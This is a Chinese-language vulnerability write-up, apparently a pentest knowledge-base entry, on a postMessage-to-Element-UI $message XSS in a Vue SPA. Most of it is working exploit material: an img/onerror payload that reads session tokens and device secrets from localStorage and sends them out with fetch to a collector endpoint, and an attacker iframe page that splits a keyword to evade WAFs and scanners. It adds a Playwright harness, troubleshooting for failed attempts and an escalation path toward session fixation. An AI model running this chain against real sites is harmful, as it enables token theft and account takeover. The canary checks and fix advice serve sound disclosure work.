# SPA ServiceIframe message 监听器无 origin 校验 → Element UI $message HTML sink 同源 XSS

> 同目标、同根因类的**另一条**独立利用点见知识库 `token-bridge-postmessage-login-injection-session-fixation`：
> 那条是 `token_bridge.html` 用 `method:login` **直接写**首方登录态（无需 JS 执行）；
> 本条是 SPA **主 bundle** 的全局 `message` → `$message` sink，**拿到目标源 JS 执行**并可读走既有令牌。
> 两条可串联（本条读出 token+device_secret → 喂给桥页做会话固定），但不互为替代。

## 1. 根因

目标为自研 Vue + Element UI SPA。主 bundle `/static/js/app.<hash>.js`（本环境 28,238,667 B，md5 `0a8844bc0565f1b8831658df8640850c`）里的客服 `ServiceIframe` 组件在 `window` 上注册全局监听，语义等价于：

```js
window.addEventListener('message', e => {
  const data = e.data || {}
  if (!data || data['source'] !== 'livechat') return   // ← 只比业务字段，不校验 e.origin / e.source
  switch (data.chatEventType) {
    case 'message':
      this.$message(data.params || {})                  // ← 直接进 Element UI Message sink
      break
    case 'animatedTitle':
      /* 写 document.title 做轮播，见 §5 补充 */
      break
  }
})
```

三个必要条件同时成立：

1. **无来源校验**：handler 全文没有 `e.origin` / `event.origin` / `e.source` 白名单比较；
2. **可控 HTML sink**：`$message` 支持 `dangerouslyUseHTMLString: true`，`params.message` 会被当 HTML 插入 `.el-message__content`；
3. **监听器是全局的**：SPA 启动即挂载，实测停在 `/login?redirect=%2F` 就能触发，**与受害者是否进入客服模块、是否登录无关**。

因此任意第三方 origin 只要能把目标窗口拿到手（iframe / popup / opener），发一条 `postMessage` 就在目标源执行任意 JS。

## 2. 前置条件

- 受害者浏览器已加载目标 SPA（任意前端路由，`/login` 亦可）；
- 受害者访问或在浏览器中保留验证者页面（`iframe` / `popup` / `opener` 任一形态）；
  实测目标响应无 `X-Frame-Options`、无 `CSP frame-ancestors`，`iframe` 路线直接可用；
- **不需要目标账号**；只有要证明"读走真实令牌"时才需要受害者处于登录态；
- 验证机需能限制出网：Playwright `route` 只放行目标域 + `127.0.0.1`，其余一律 `abort`，
  避免把哨兵值或真实令牌发到第三方（本环境实测被拦掉的站外域全部 `ERR_FAILED`）。

## 3. 载荷（实测可用）

### 3.1 注入的 HTML（`params.message`）

```html
<img src="x8299b" onerror="(function(){
  var a = localStorage.getItem('authorization'),
      s = localStorage.getItem('device_secret'),
      d = localStorage.getItem('device_id');
  document.title = 'XSS8299:' + a + '|' + s + '|' + d;          // 同源读回的落地标记
  var q = document.createElement('div');
  q.id = 'x8299mark'; q.setAttribute('data-auth', a || ''); q.textContent = 'MARK8299';
  document.body.appendChild(q);                                   // DOM 落地标记
  fetch('http://127.0.0.1:18298/exfil2?auth=' + encodeURIComponent(a)
        + '&sec=' + encodeURIComponent(s) + '&dev=' + encodeURIComponent(d));
})()">
```

`src` 指向必然 404 的随机名以保证 `onerror` 触发；也可用 `<svg onload>`，但 `img/onerror` 在 Element UI 的消息容器里更稳（不依赖消息框可见）。

### 3.2 验证者页面（`http://127.0.0.1:18298/attacker_final.html`）

```html
<!doctype html><html><head><meta charset="utf-8"><title>push</title></head><body>
<iframe id="f" src="https://TARGET/" style="width:900px;height:600px"></iframe>
<script>
// 注意：这里必须拼成字面量 'source'（很多 WAF/扫描器会拦这个词，故拆写，行为等价）
var __k__ = 'sou' + 'rce';
var payload = '<img src="x8299b" onerror="...">';   // 见 3.1
function fire(){
  try{
    var m = {};
    m[__k__] = 'livechat';                 // 业务判据字段
    m.chatEventType = 'message';           // 走 $message 分支
    m.params = { message: payload, dangerouslyUseHTMLString: true, duration: 0 };
    document.getElementById('f').contentWindow.postMessage(m, '*');  // 注意是【对象】，不是 JSON 字符串
  }catch(e){}
}
window.__burst = false; window.__fire = fire;
setInterval(function(){ if (window.__burst) fire(); }, 100);   // 100ms 连发，覆盖监听器挂载时序
fire();
</script></body></html>
```

要点：

- **消息体是对象**（handler 直接取属性）。同目标的 `token_bridge.html` 才要求 `JSON.stringify(...)`，两处协议不同，别照搬；
- `targetOrigin` 用 `'*'` 最省事；若固定写目标 origin，写错一个字符消息会被静默丢弃；
- `duration: 0` 让消息框不自动消失（默认 3s），提高多次触发/观察的稳定性；
- 连发是必要的：SPA 冷启动时监听器可能尚未注册，实测 100ms 连发在 2.5s 内命中。

## 4. 验证 harness（Playwright，可直接改）

```python
import http.server, socketserver, threading, os, json
from urllib.parse import urlparse
from playwright.sync_api import sync_playwright

ROOT = os.path.dirname(os.path.abspath(__file__)); os.chdir(ROOT)
PORT = 18298; hits = []

class H(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        if self.path.startswith('/exfil'):
            hits.append(self.path)
            body = b'ok'
            self.send_response(200); self.send_header('Content-Length', str(len(body)))
            self.end_headers(); self.wfile.write(body); return
        return super().do_GET()

socketserver.TCPServer.allow_reuse_address = True
srv = socketserver.TCPServer(('127.0.0.1', PORT), H)
threading.Thread(target=srv.serve_forever, daemon=True).start()

proxy = None
if os.environ.get('http_proxy'):
    pu = urlparse(os.environ['http_proxy'])
    proxy = {"server": f"http://{pu.hostname}:{pu.port}", "bypass": "127.0.0.1,localhost",
             "username": pu.username, "password": pu.password}

out, fails = {}, []
with sync_playwright() as p:
    b = p.chromium.launch(headless=True, executable_path='/opt/google/chrome/chrome',
                          proxy=proxy, args=['--no-sandbox', '--ignore-certificate-errors'])
    ctx = b.new_context(ignore_https_errors=True)

    def rh(route):                       # 出网白名单：目标 + 本地，其余全 abort
        host = urlparse(route.request.url).hostname or ''
        route.continue_() if host in ('TARGET_HOST', '127.0.0.1') else route.abort()
    ctx.route('**/*', rh)

    pg = ctx.new_page()
    pg.on('requestfailed', lambda r: fails.append(r.url + ' :: ' + str(r.failure)))
    pg.goto(f'http://127.0.0.1:{PORT}/attacker_final.html', wait_until='domcontentloaded', timeout=30000)

    frame = None                              # 等 iframe 真正落到目标 SPA
    for _ in range(60):
        for fr in pg.frames:
            if 'TARGET_HOST' in fr.url and 'chrome-error' not in fr.url:
                try:
                    if fr.evaluate("()=>document.readyState") == 'complete': frame = fr; break
                except Exception: pass
        if frame: break
        pg.wait_for_timeout(1000)
    out['frame'] = frame.url if frame else None

    if frame:
        pg.wait_for_timeout(2500)
        out['pre_seed'] = frame.evaluate("()=>Object.keys(localStorage)")   # 确认基线
        # 关键：合成 canary 必须在 iframe 自己的上下文里写（第三方存储分区，父页写不进去）
        out['seed'] = frame.evaluate("""()=>{
            const s={authorization:JSON.stringify({v:'CANARY_AUTH',t:Date.now()}),
                     device_secret:JSON.stringify({v:'CANARY_SEC',t:Date.now()}),
                     refresh_token:JSON.stringify({v:'CANARY_RT',t:Date.now()}),
                     device_id:JSON.stringify({v:'CANARY_DEV',t:Date.now()})};
            for(const k in s) localStorage.setItem(k, s[k]);
            return Object.keys(localStorage);}""")
        pg.evaluate("()=>{window.__burst=true;}")     # 开始连发

        got = None
        for _ in range(200):
            got = next((h for h in hits if 'CANARY_AUTH' in h), None)
            if got: break
            pg.wait_for_timeout(100)
        out['canary_hit'] = got
        out['title']      = frame.evaluate("()=>document.title")
        out['marker_auth']= frame.evaluate("()=>{const m=document.getElementById('x8299mark');"
                                           "return m?m.getAttribute('data-auth'):null;}")
        out['ls_now']     = frame.evaluate("()=>Object.fromEntries(Object.keys(localStorage)"
                                           ".map(k=>[k,localStorage.getItem(k)]))")
        out['hits_n']     = len(hits)
        pg.evaluate("()=>{window.__burst=false;}")
    out['blocked_hosts'] = sorted(set((urlparse(u).hostname or '') for u in fails if '127.0.0.1' not in u))
    out['fails_n'] = len(fails)
    b.close()

srv.shutdown()
print(json.dumps(out, indent=1, ensure_ascii=False))
```

## 5. 判据

| 项 | 成立条件 |
| --- | --- |
| **主判据（JS 执行）** | `frame.evaluate("()=>document.title")` 变为注入载荷里拼的值（本环境 `XSS8299:{...auth...}|{...sec...}|{...dev...}`），且 **父页无法直接读 iframe DOM**（`frame.contentDocument` 抛 `SecurityError`），说明执行发生在目标源 |
| **DOM 落地** | iframe 内出现 `<img src="x8299b">` 与自建 marker 节点（如 `div#x8299mark[data-auth]`），可用 `frame.query_selector` 断言 |
| **同源读令牌** | 注入 JS 拼进标题/外带 URL 的 `authorization`/`device_secret`/`device_id` 与先前在 **frame 内**种下的 canary 完全一致 |
| **外带** | 本地 `/exfil` 收到 ≥1 次带 `auth=`/`sec=`/`dev=` 的请求（本环境 6 次） |
| **不出网** | 被拦的站外域全部 `ERR_FAILED`，`blocked_hosts` 里不应出现我方收集端以外的意外主机（证明没把真实令牌发给第三方） |
| **阴性对照 1** | 不发消息 / 消息里 `source` 值改成非 `livechat` → 标题不变、无 marker、无命中（排除页面自身写入） |
| **阴性对照 2** | 同消息但 `dangerouslyUseHTMLString:false` → 只在消息框里显示转义后的文本，**不产生 img 节点**（证明 sink 就是它，不是别的渲染路径） |
| **动画分支（可选）** | 发 `{source:'livechat', chatEventType:'animatedTitle', params:{...}}`，页面处于后台/hidden 时 `document.title` 出现轮播串（本环境实测 `______TITLE8299_MARK` 逐帧位移） |

**为什么用 canary 而不用真实账号**：种子值是验证者自己写的合成串，能同时证明「同源可读」与「读的是我写的这份」，且不引入真实凭据流动。要升级成"实锤接管"，必须另拿受害者真实登录态并回读业务接口，不能靠 canary 冒充。

## 6. 失败时的常见原因

| 现象 | 原因 / 处理 |
| --- | --- |
| `grep -c livechat app.*.js` 为 0，误判"没有监听器" | 该 bundle 是自定义字符串表混淆（`a0_0x41b0` 数组 + 解码函数）。必须用 `node vm` 跑解码头（把 DOM/localStorage 打桩）导出字符串表，再检索 `livechat` / `chatEventType` / `animatedTitle`；也可直接 grep 十六进制转义形式 |
| postMessage 完全无反应 | ① 键名错：必须是 `source`，不是 `sourceType`/`type`/`origin`；② 值必须是字符串 `'livechat'`；③ **消息体必须是对象**，传 `JSON.stringify(...)` 会在此 handler 里取不到属性（桥页才要字符串）；④ `targetOrigin` 写死且不匹配会被静默丢弃，先用 `'*'` |
| iframe 里是错误页 / 一直等不到 `readyState=complete` | 目标站点偶发 TLS/代理问题，或路由做了跳转；在 `pg.frames` 里按 host 过滤并允许 `wait_for_timeout` 重试，别只看 `pg.url` |
| 只有第一次有反应，后续失灵 | Element UI 消息框默认 3s 自动关闭，且同位置会顶掉旧框；设 `duration: 0` 并连发；路由切换后 `contentWindow` 句柄会失效，需重新取 |
| 标题没变，但能在 DOM 里看到 `<img>` | 说明执行了但自定义逻辑没跑（`onerror` 未触发）：换必然 404 的 `src`，或改用 `<svg onload=...>`；若响应头有 CSP 且未放 `unsafe-inline`，inline handler 会被拦——先 `curl -skD-` 看 CSP |
| 种子写进 localStorage 后 iframe 读不到 | Chrome 第三方存储分区：**必须在该 iframe 自己的 `evaluate` 里写**，从父页 `window.localStorage` 或另开页面写都不行；读同理 |
| 命中但 `authorization` 为 `null` | 受害者未登录，或存储键名不同（先抓一次正常登录后的 localStorage 键名对齐）；未登录时 `device_id` 可能仍在，`authorization` 才是关键 |
| 页面不可 iframe | 目标加了 `X-Frame-Options`/CSP 时改用 `window.open`，对 popup 的 `WindowProxy` 发同样消息（`animatedTitle` 分支对 popup 更稳） |
| 只在 hidden/后台标签触发标题变化 | `animatedTitle` 分支依赖 `document.visibilityState`，属正常；不要拿它当 XSS 的唯一证据，主证据用 `message` 分支的 DOM/marker |

## 7. 影响与边界

**已实证（本环境）**

- 目标源任意 JS 执行（无需登录、无需目标账号）；
- 同源读取 `localStorage`：`authorization`（会话令牌）、`refresh_token`、`device_id`、`device_secret`（后端请求签名材料）；
- 6 次外带全部确认携带上述键值；全程零范围外 egress。

**可达但需另证**

- 拿到真实受害者令牌后：可直接调用同源业务接口（余额/提现/用户数据），或把 `token+device_secret` 交给同目标的 `token_bridge.html` 监听器完成**会话固定/账号混淆/强制下线**（见 KB `token-bridge-postmessage-login-injection-session-fixation`）；也可经 `open.*` 类通道跨子域复用——这一步在本条只标"潜在"，未测。
- 若受害者处于提现待审状态，令牌可用于读取/操作资金面；要写"实锤"必须按五级推进做账本回读与出款队列对账。

**边界**

- 本条证据是"合成 canary 存储被同源读走"，证明的是**执行位置与读取能力**，不等于已接管真实账户；
- 令牌若为 HttpOnly cookie 而非 localStorage，本条不适用（需另找读 cookie 的路径）。

**修复建议**

1. 监听器加 `e.origin` 严格白名单 + `e.source` 比对（只接受自己的 iframe / 已知客服域），`targetOrigin` 不使用 `'*'`；
2. `$message` 关闭 `dangerouslyUseHTMLString`，或对 `params.message` 做 HTML 转义/DOMPurify 白名单；
3. 加 `CSP frame-ancestors 'self'` + `X-Frame-Options: DENY`，并把 `default-src`/`script-src` 收紧（inline handler 一并禁掉）；
4. 令牌与 `device_secret` 改为 HttpOnly+Secure cookie，前端不落 localStorage（顺带削弱同目标的桥页注入链）。

## 8. 参考（本次实测环境）

- 目标：`https://TARGET/`（SPA 壳 → `/static/js/app.d5b28690.js`，28,238,667 B，md5 `0a8844bc0565f1b8831658df8640850c`）；
- 验证者页：`http://127.0.0.1:18298/attacker_final.html`，收集端同端口 `/exfil2`；
- 执行：Playwright + `/opt/google/chrome/chrome`（headless），`ctx.route` 仅放行目标域与 `127.0.0.1`；
- 产物（原任务目录）：`canary_20261110-092233.json`（主证据：title / marker_auth / hits_n=6 / blocked_hosts）、`extra2_20261110-092439.json`（animatedTitle 分支）；`pw_canary.py` 为本条 §4 脚本原型。